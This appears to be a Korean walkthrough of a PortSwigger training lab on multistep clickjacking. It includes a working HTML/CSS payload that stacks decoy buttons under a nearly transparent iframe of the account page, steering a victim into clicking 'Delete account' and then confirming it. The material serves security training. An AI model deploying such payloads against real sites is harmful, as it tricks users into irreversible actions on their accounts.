# 여러 단계로 이루어진 클릭재킹

- 원문: [Lab](https://portswigger.net/web-security/clickjacking/lab-multistep)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

두 단계(삭제 → 확인)를 모두 클릭재킹으로 통과.

## 풀이

계정 삭제가 2단계(삭제 버튼 → 확인 "Yes")라 클릭 2번을 각각 다른 위치에 유도한다.

1. 대상에 로그인하고 계정 페이지를 연다.
2. 익스플로잇 서버 body에 투명 iframe + 미끼 2개를 올린다:

```html
<style>
iframe { position:relative; width:500px; height:700px; opacity:0.0001; z-index:2; }
.firstClick, .secondClick { position:absolute; top:330px; left:50px; z-index:1; }
.secondClick { top:285px; left:225px; }
</style>
<div class="firstClick">Test me first</div>
<div class="secondClick">Test me next</div>
<iframe src="YOUR-LAB-ID.web-security-academy.net/my-account"></iframe>
```

3. 처음에는 `opacity:0.1`로 두고 `firstClick`을 "Delete account" 버튼에, `secondClick`을 확인 페이지의 "Yes"에 맞춘 뒤, 제출용으로 `opacity:0.0001`로 낮춘다.
4. 저장 후 피해자에게 전달 — 피해자가 두 미끼를 차례로 클릭하면 계정이 삭제된다.

## 포인트

- 다단계 동작은 각 단계 버튼 위치에 미끼를 겹쳐 연속 클릭을 유도한다.
- `opacity`를 아주 낮춰 iframe을 사실상 투명하게 만들되, 정렬은 먼저 보이는 상태로 맞춘 뒤 낮춘다.
